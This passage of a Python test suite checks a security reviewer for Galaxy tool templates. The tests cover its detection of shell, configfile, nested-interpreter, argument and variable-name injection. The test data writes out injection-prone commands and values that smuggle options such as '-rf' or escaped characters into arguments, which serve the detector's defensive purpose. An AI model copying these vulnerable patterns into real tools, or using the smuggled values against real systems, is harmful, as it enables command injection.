        ("import os\nos.system('tool \"$expr_no_quote\"')", {("configfile-injection", "high")}),
        ("import os\nos.system('tool \"$letters\"')", set()),
        # A list of arguments runs no shell.
        ("import subprocess\nsubprocess.run(['tool', '$text'])", set()),
    ],
)
def test_value_in_a_string_a_shell_runs(tmp_path, content, expected):
    found = rules(review(tmp_path, "python '$script'", CONFIG.format(f"<![CDATA[{content}]]>")))
    assert found - {("configfile-injection", "low")} == expected


def test_json_in_an_f_string(tmp_path):
    # json.dumps() keeps braces, which the f-string it is written in evaluates.
    content = "#import json\nx = f'${json.dumps(str($expr_no_quote))}'"
    found = rules(review(tmp_path, "python '$script'", CONFIG.format(f"<![CDATA[{content}]]>")))
    assert found - {("configfile-injection", "low")} == {("configfile-injection", "high")}


def test_braces_in_an_f_string_are_code(tmp_path):
    braces = (
        '<inputs><param name="p" type="text"><sanitizer><valid initial="string.printable">'
        '<remove value="&apos;"/><remove value="&quot;"/><remove value="\\"/></valid></sanitizer></param></inputs>'
    )
    path = os.path.join(tmp_path, "fstring.xml")
    for content, expected in [
        ("print(f\"No genes starting with '$p' found.\")", {("configfile-injection", "high")}),
        ("print(\"No genes starting with '$p' found.\")", set()),
    ]:
        with open(path, "w") as fh:
            fh.write(
                f'<tool id="f" name="f" version="1" profile="24.2"><command>python \'$script\'</command>'
                f'<configfiles><configfile name="script"><![CDATA[{content}]]></configfile></configfiles>{braces}</tool>'
            )
        assert rules(review_tool_source(get_tool_source(path))) == expected


DYNAMIC_CONDITIONAL = """<tool id="t" name="t" version="1" profile="24.2">
  <command><![CDATA[echo '$meta.anything' > '$out']]></command>
  <inputs>
    <param name="kind" type="select"><option value="a">a</option></param>
    <conditional name="meta" value_from="self:app.datatypes_registry.get_upload_metadata_params" value_ref="kind"/>
  </inputs>
  <outputs><data name="out" format="txt"/></outputs>
</tool>
"""


def test_conditional_built_at_run_time_is_any_value(tmp_path):
    path = os.path.join(tmp_path, "tool.xml")
    with open(path, "w") as fh:
        fh.write(DYNAMIC_CONDITIONAL)
    report = review_tool_source(get_tool_source(path))
    findings = [f for f in report.findings if f.rule == "shell-injection"]
    assert findings and not any(f.checkable for f in findings)


@pytest.mark.parametrize("program", ["perl -e 'print $word;'", "ruby -e 'puts $word'"])
def test_letters_alone_are_code_in_perl_and_ruby(tmp_path, program):
    report = review(tmp_path, program)
    findings = [f for f in report.findings if f.rule == "nested-interpreter"]
    assert findings and not any(f.checkable for f in findings)


@pytest.mark.parametrize(
    "program,interpolating",
    [
        ("""perl -e 'print "$free";'""", {"$", "@"}),
        ("""ruby -e 'puts "$free"'""", {"#"}),
        ("""python -c 'print("$free")'""", set()),
    ],
)
def test_double_quoted_strings_that_run_code(tmp_path, program, interpolating):
    report = review(tmp_path, program)
    breakout = set().union(*(f.breakout for f in report.findings if f.rule == "nested-interpreter"))
    assert interpolating <= breakout
    if not interpolating:
        assert not breakout & {"$", "@", "#"}


@pytest.mark.parametrize(
    "command,code",
    [
        ("perl -e 'print $word;'", True),
        ("perl -w -e 'print $word;'", True),
        ("perl '$input' -e '$word'", False),
        ("python -c 'print(\"$free\")'", True),
        ("python script.py -c 'print(\"$free\")'", False),
        ("bash -c 'echo \"$free\"'", True),
        ("bash run.sh -c 'echo \"$free\"'", False),
    ],
)
def test_an_interpreter_flag_after_the_script_belongs_to_the_script(tmp_path, command, code):
    report = review(tmp_path, command)
    assert any(f.rule == "nested-interpreter" for f in report.findings) == code


@pytest.mark.parametrize("reader", ["bash", "dash", "ksh"])
def test_a_configfile_any_shell_runs_is_a_script(tmp_path, reader):
    script = CONFIG.format("echo $free")
    report = review(tmp_path, f"{reader} '$script'", script)
    assert ("configfile-injection", "high") in rules(report) or ("shell-injection", "high") in rules(report)


@pytest.mark.parametrize("interpreter", ["lua", "julia"])
def test_inline_code_of_other_interpreters(tmp_path, interpreter):
    report = review(tmp_path, f"""{interpreter} -e 'print("$free")'""")
    assert any(f.rule == "nested-interpreter" for f in report.findings)


@pytest.mark.parametrize(
    "value,expected",
    [
        ("-rf", {LEADING_DASH, DASH_WORD}),
        # The shell removes the quote: `'$x'` with `'-rf` gives `''-rf'`.
        ("'-rf", {LEADING_DASH, DASH_WORD}),
        ("a' '-rf", {DASH_WORD}),
        # A template can strip the space.
        (" -rf", {LEADING_DASH, DASH_WORD}),
        ("a-b c-d", set()),
        ("x ~/y", {TILDE_WORD}),
        ("a~b", set()),
        # A backslash that escapes a character of the value; a last one escapes the template's.
        ("a\\x3b", {ESCAPE}),
        ("a\\", set()),
    ],
)
def test_marks_tell_what_a_word_starts_with(value, expected):
    assert marks(value) == expected


@pytest.mark.parametrize(
    "command,expected",
    [
        ("export $text=1", {("variable-name", "high"), ("argument-injection", "medium")}),
        ("local '$text'", {("variable-name", "high")}),
        ("declare -x NAME$text=1", {("variable-name", "high"), ("argument-injection", "medium")}),
        # `command` makes export split its operands, as env always does.
        ("command export A=$text", {("argument-injection", "high")}),
        ("env A=$text tool", {("argument-injection", "high")}),
        ("export A=$text", {("argument-injection", "medium")}),
        ("export A='$text'", set()),
        # The shell does not split a prefix assignment, which the review still rates as an unquoted word.
        ("A=$text tool", {("argument-injection", "medium")}),
    ],
)
def test_variable_assignments(tmp_path, command, expected):
    found = rules(review(tmp_path, command)) - {("option-injection", "low")}
    assert {r for r in found if r[0] in ("variable-name", "argument-injection")} == expected


@pytest.mark.parametrize("template_job_parameters,expected", [(frozenset(), set()), (frozenset({"foo"}), {"foo"})])
def test_strict_check_reads_the_job_parameters_a_template_names(tmp_path, template_job_parameters, expected):
    path = os.path.join(tmp_path, "tool.xml")
    with open(path, "w") as fh:
        fh.write(f"""<tool id="t" name="t" version="1" profile="24.2"><command>tool</command>
  <inputs>{INPUTS}</inputs><outputs><data name="out" format="txt"/></outputs></tool>""")
    model = build_model(get_tool_source(path), template_job_parameters)
    refs = model.sources(frozenset({"foo", "free", "__user_email__"}), frozenset({"foo", "free"}))
    assert {ref.key for ref in refs if ref.accessor == "special"} - {"__user_email__"} == expected


def test_strict_check_reads_the_job_parameters_of_the_names_a_template_looks_up(tmp_path):
    # Not Cheetah's own names and locals, attributes, the template object's, nor a local set on every path to

    # the lookup: a loop variable in its loop, a lambda's argument, a comprehension's target. The namespace
    # answers with its keys before the attributes of the TreeDict Galaxy retries it as ($data).
    command = """#def show($arg)
echo '$arg' '$data' '$self.searchList';
#end def
$show('x')
echo '$trans' '$write' '$SL' '$_filter';
#set $local = 'a'
#if $text == 'x'
#set $maybe = 'b'
#end if
#set $upper = [$f.upper() for $f in $text.split(',')]
#set $fn = lambda g: $g.lower()
#for $e in $text.split(',')
echo '$e.upper()' '$local' '$maybe' '$undeclared' '$getVar("by_name", "")' '$fn($e)' '$upper';
#end for
echo '$searchList' > /dev/null"""
    report = review(tmp_path, command)
    assert "command" in report.unchecked_locations
    assert {ref.key for ref in report.reads["command"] if ref.accessor == "special"} == {
        "maybe",
        "undeclared",
        "by_name",
        "data",
    }
